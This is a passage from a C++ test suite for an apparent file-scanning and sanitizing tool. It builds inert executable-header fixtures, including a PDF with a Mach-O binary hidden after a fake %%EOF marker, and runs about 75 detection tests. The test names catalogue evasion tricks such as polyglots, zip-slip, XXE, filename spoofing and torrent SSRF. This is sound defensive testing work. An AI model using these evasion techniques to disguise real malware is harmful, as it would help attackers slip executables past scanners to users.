        0xCA, 0xFE, 0xBA, 0xBE, // FAT_MAGIC
        0x00, 0x00, 0x00, 0x02, // nfat_arch = 2
        0x01, 0x00, 0x00, 0x0C, // cputype = ARM64
        0x00, 0x00, 0x00, 0x00, // cpusubtype
        0x00, 0x00, 0x40, 0x00, // offset
        0x00, 0x01, 0x00, 0x00, // size
        0x00, 0x00, 0x00, 0x0E, // align = 14 (16 KiB)
    };
    CHECK_EQ(scan_embedded_exec_signatures(macho_fat).size(), size_t(1));

    // 2e. Valid Java ClassFile (Java 17 = major 61)
    ByteVec java_cls = {
        0xCA, 0xFE, 0xBA, 0xBE, // magic
        0x00, 0x00,             // minor = 0
        0x00, 0x3D,             // major = 61 (Java 17)
        0x00, 0x10,             // constant_pool_count = 16
    };
    CHECK_EQ(scan_embedded_exec_signatures(java_cls).size(), size_t(1));

    // 2f. Valid ELF64 LE and real Mach-O hidden between %%EOF markers -> RED (PDF_TRAILING_EXEC)
    CHECK_EQ(scan_embedded_exec_signatures(make_valid_elf64_le_header()).size(), size_t(1));
    ByteVec evil_lin = ascii_to_bytes("%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n%%EOF\n");
    evil_lin.insert(evil_lin.end(), macho64_arm64.begin(), macho64_arm64.end());
    ByteVec fake_eof = ascii_to_bytes("\n%%EOF\n");
    evil_lin.insert(evil_lin.end(), fake_eof.begin(), fake_eof.end());
    auto r_lin_evil = scan_file(env.write_file("fake_eof_macho.pdf", evil_lin));
    CHECK_EQ(r_lin_evil.verdict, Verdict::RED);
    CHECK(finding_codes(r_lin_evil).count("PDF_TRAILING_EXEC") == 1);
}

} // namespace

int main() {
    struct TestCase {
        const char* name;
        void (*fn)();
    };

    const TestCase tests[] = {
        {"test_clean_pdf_with_benign_goto_openaction", test_clean_pdf_with_benign_goto_openaction},
        {"test_malicious_pdf_javascript_and_obfuscation", test_malicious_pdf_javascript_and_obfuscation},
        {"test_malicious_pdf_launch_in_flate_stream", test_malicious_pdf_launch_in_flate_stream},
        {"test_clean_epub", test_clean_epub},
        {"test_malicious_epub_script_and_xxe_and_zipslip", test_malicious_epub_script_and_xxe_and_zipslip},
        {"test_nested_zip_catches_inner_disguised_exec_and_depth_limit", test_nested_zip_catches_inner_disguised_exec_and_depth_limit},
        {"test_clean_targz", test_clean_targz},
        {"test_malicious_targz_tarslip_symlink_and_nested_zip", test_malicious_targz_tarslip_symlink_and_nested_zip},
        {"test_disguised_macho_as_pdf", test_disguised_macho_as_pdf},
        {"test_double_extension_and_unicode_rlo", test_double_extension_and_unicode_rlo},
        {"test_png_trailing_exec_polyglot", test_png_trailing_exec_polyglot},
        {"test_mkv_clean_and_trailing_exec", test_mkv_clean_and_trailing_exec},
        {"test_flac_clean_and_metadata_exec", test_flac_clean_and_metadata_exec},
        {"test_wav_clean_and_trailing_elf", test_wav_clean_and_trailing_elf},
        {"test_ogg_clean_and_trailing_exec", test_ogg_clean_and_trailing_exec},
        {"test_virustotal_lookup_verdicts", test_virustotal_lookup_verdicts},
        {"test_config_key_persistence_and_permissions", test_config_key_persistence_and_permissions},
        {"test_vt_quota_tracking_cache_and_rate_limiting", test_vt_quota_tracking_cache_and_rate_limiting},
        {"test_allowlist_downgrades_yellow_but_never_red", test_allowlist_downgrades_yellow_but_never_red},
        {"test_sanitize_epub_drops_yellow_and_red_to_green", test_sanitize_epub_drops_yellow_and_red_to_green},
        {"test_sanitize_png_polyglot_drops_to_green", test_sanitize_png_polyglot_drops_to_green},
        {"test_sanitize_refuses_in_place_overwrite", test_sanitize_refuses_in_place_overwrite},
        {"test_sanitize_rm_deletes_original_only_on_green", test_sanitize_rm_deletes_original_only_on_green},
        {"test_malwarebazaar_lookup_verdicts", test_malwarebazaar_lookup_verdicts},
        {"test_determinism_identical_json", test_determinism_identical_json},
        {"test_cli_exit_codes", test_cli_exit_codes},
        {"test_rules_toml_rejects_unknown_field", test_rules_toml_rejects_unknown_field},
        {"test_zip64_integer_overflow_does_not_crash", test_zip64_integer_overflow_does_not_crash},
        {"test_tar_pax_underflow_and_corrupt_trailer_does_not_mask_danger", test_tar_pax_underflow_and_corrupt_trailer_does_not_mask_danger},
        {"test_concatenated_gzip_tar_detected", test_concatenated_gzip_tar_detected},
        {"test_single_compressed_gz_executable_detected", test_single_compressed_gz_executable_detected},
        {"test_pdf_hardening_evasions_and_huge_objnum", test_pdf_hardening_evasions_and_huge_objnum},
        {"test_png_and_jpeg_fake_eof_evasion_and_metadata_exec", test_png_and_jpeg_fake_eof_evasion_and_metadata_exec},
        {"test_mp4_overflow_and_small_tail_exec", test_mp4_overflow_and_small_tail_exec},
        {"test_symlink_loop_protection_in_collect_targets", test_symlink_loop_protection_in_collect_targets},
        {"test_standalone_svg_and_nested_pdf_in_zip_and_schemas_domain", test_standalone_svg_and_nested_pdf_in_zip_and_schemas_domain},
        {"test_epub_sanitizer_resists_regex_bypasses", test_epub_sanitizer_resists_regex_bypasses},
        {"test_util_hardening_limits_and_portability", test_util_hardening_limits_and_portability},
        {"test_pdf_slash_endobj_missing_endobj_and_ascii85", test_pdf_slash_endobj_missing_endobj_and_ascii85},
        {"test_zip_nul_byte_duplicate_and_lfh_mismatch", test_zip_nul_byte_duplicate_and_lfh_mismatch},
        {"test_tar_pax_global_and_gzip_32k_boundary", test_tar_pax_global_and_gzip_32k_boundary},
        {"test_epub_sanitizer_deep_nesting_xml_stylesheet_and_entity_url", test_epub_sanitizer_deep_nesting_xml_stylesheet_and_entity_url},
        {"test_root_symlink_app_bundle_and_invalid_timeout", test_root_symlink_app_bundle_and_invalid_timeout},
        {"test_png_compressed_itxt_and_mkv_attachments_and_mp3_no_dup", test_png_compressed_itxt_and_mkv_attachments_and_mp3_no_dup},
        {"test_pdf_comment_obj_evasion_chained_filters_and_octal_uri", test_pdf_comment_obj_evasion_chained_filters_and_octal_uri},
        {"test_sanitizer_abrupt_comment_style_entities_and_plain_zip_svg", test_sanitizer_abrupt_comment_style_entities_and_plain_zip_svg},
        {"test_detect_magic_utf8_boundary_bom_and_json_underflow", test_detect_magic_utf8_boundary_bom_and_json_underflow},
        {"test_sanitizer_preserves_xhtml_backslashes_and_strips_image_metadata_and_svg", test_sanitizer_preserves_xhtml_backslashes_and_strips_image_metadata_and_svg},
        {"test_pdf_objstm_chained_filters_and_indirect_uri", test_pdf_objstm_chained_filters_and_indirect_uri},
        {"test_mp4_moov_udta_and_ogg_opustags_and_tar_metadata_bomb", test_mp4_moov_udta_and_ogg_opustags_and_tar_metadata_bomb},
        {"test_sanitizer_style_tag_script_escape_and_png_custom_chunk_and_jpeg_adobe", test_sanitizer_style_tag_script_escape_and_png_custom_chunk_and_jpeg_adobe},
        {"test_pdf_uncompressed_objstm_and_zip_fake_eocd_and_stored_mismatch", test_pdf_uncompressed_objstm_and_zip_fake_eocd_and_stored_mismatch},
        {"test_markup_entity_and_utf16_svg_and_tar_trailing_exec", test_markup_entity_and_utf16_svg_and_tar_trailing_exec},
        {"test_pdf_unmatched_paren_embedded_endstream_objstm_dup_and_indirect_filter", test_pdf_unmatched_paren_embedded_endstream_objstm_dup_and_indirect_filter},
        {"test_zip_fake_empty_eocd_and_gzip_tar_trailing_exec_and_pax_global_meta", test_zip_fake_empty_eocd_and_gzip_tar_trailing_exec_and_pax_global_meta},
        {"test_html5_doctype_differential_entities_css_space_srcset_and_utf16_cdr", test_html5_doctype_differential_entities_css_space_srcset_and_utf16_cdr},
        {"test_jpeg_app0_mp4_uuid_mkv_tags_ogg_multipage_json_ub_and_equivalent_inplace", test_jpeg_app0_mp4_uuid_mkv_tags_ogg_multipage_json_ub_and_equivalent_inplace},
        {"test_pdf_r7_objstm_overlap_oom_unclosed_parens_eof_in_obj_and_endstream_deadzone", test_pdf_r7_objstm_overlap_oom_unclosed_parens_eof_in_obj_and_endstream_deadzone},
        {"test_tar_r7_xz_trailing_exec_conttype_pax_clear_and_nested_gz_exec", test_tar_r7_xz_trailing_exec_conttype_pax_clear_and_nested_gz_exec},
        {"test_zip_r7_fake_eocd_in_comment_dir_nul_symlink_nul_and_nested_tail", test_zip_r7_fake_eocd_in_comment_dir_nul_symlink_nul_and_nested_tail},
        {"test_markup_r7_bogus_pi_cdata_nested_lt_stray_quote_css_entities_and_public_dtd", test_markup_r7_bogus_pi_cdata_nested_lt_stray_quote_css_entities_and_public_dtd},
        {"test_magic_r7_utf16_nonascii_gif_html_polyglot_app_slash_and_media_gaps", test_magic_r7_utf16_nonascii_gif_html_polyglot_app_slash_and_media_gaps},
        {"test_pdf_r8_cross_obj_unclosed_paren_openaction_spoof_comment_obf_and_hex_uri", test_pdf_r8_cross_obj_unclosed_paren_openaction_spoof_comment_obf_and_hex_uri},
        {"test_markup_r8_tab_uri_closing_tag_attrs_srcset_data_comma_and_long_xml_comment", test_markup_r8_tab_uri_closing_tag_attrs_srcset_data_comma_and_long_xml_comment},
        {"test_zip_tar_r8_crc_mismatch_still_scans_double_gz_fake_concat_and_ustar_override", test_zip_tar_r8_crc_mismatch_still_scans_double_gz_fake_concat_and_ustar_override},
        {"test_media_and_core_r8_flac_tail_mkv_unknown_seg_double_dot_ext_and_vt_future_cache", test_media_and_core_r8_flac_tail_mkv_unknown_seg_double_dot_ext_and_vt_future_cache},
        {"test_r9_pdf_nondict_paren_xz_excess_zeros_and_srcset_tab_desc", test_r9_pdf_nondict_paren_xz_excess_zeros_and_srcset_tab_desc},
        {"test_bencode_parser_and_sha1_vectors", test_bencode_parser_and_sha1_vectors},
        {"test_torrent_clean_v1_v2_and_hybrid", test_torrent_clean_v1_v2_and_hybrid},
        {"test_torrent_traversal_symlinks_bidi_nul_and_double_ext", test_torrent_traversal_symlinks_bidi_nul_and_double_ext},
        {"test_torrent_media_bait_software_shortcuts_and_spoofed_exec", test_torrent_media_bait_software_shortcuts_and_spoofed_exec},
        {"test_torrent_ssrf_url_injection_xss_and_trailing_polyglot", test_torrent_ssrf_url_injection_xss_and_trailing_polyglot},
        {"test_torrent_evasions_nested_archives_and_v1_rules_compat", test_torrent_evasions_nested_archives_and_v1_rules_compat},
        {"test_large_pdf_over_512mib_mmap_and_commented_trailer", test_large_pdf_over_512mib_mmap_and_commented_trailer},
        {"test_embedded_exec_header_validation_eliminates_random_collisions", test_embedded_exec_header_validation_eliminates_random_collisions},
    };

    int passed = 0;
    for (const auto& tc : tests) {
        int before = g_failures;
        try {
            tc.fn();
        } catch (const std::exception& ex) {
            std::cerr << "  EXCEPTION in " << tc.name << ": " << ex.what() << "\n";
            ++g_failures;
        }
        if (g_failures == before) {
            std::cout << "[PASS] " << tc.name << "\n";
            ++passed;
        } else {
            std::cout << "[FAIL] " << tc.name << "\n";
        }
    }

    std::cout << "\nRan " << (sizeof(tests) / sizeof(tests[0]))
              << " tests: " << passed << " passed, " << g_failures << " failed.\n";
    return g_failures == 0 ? 0 : 1;
}
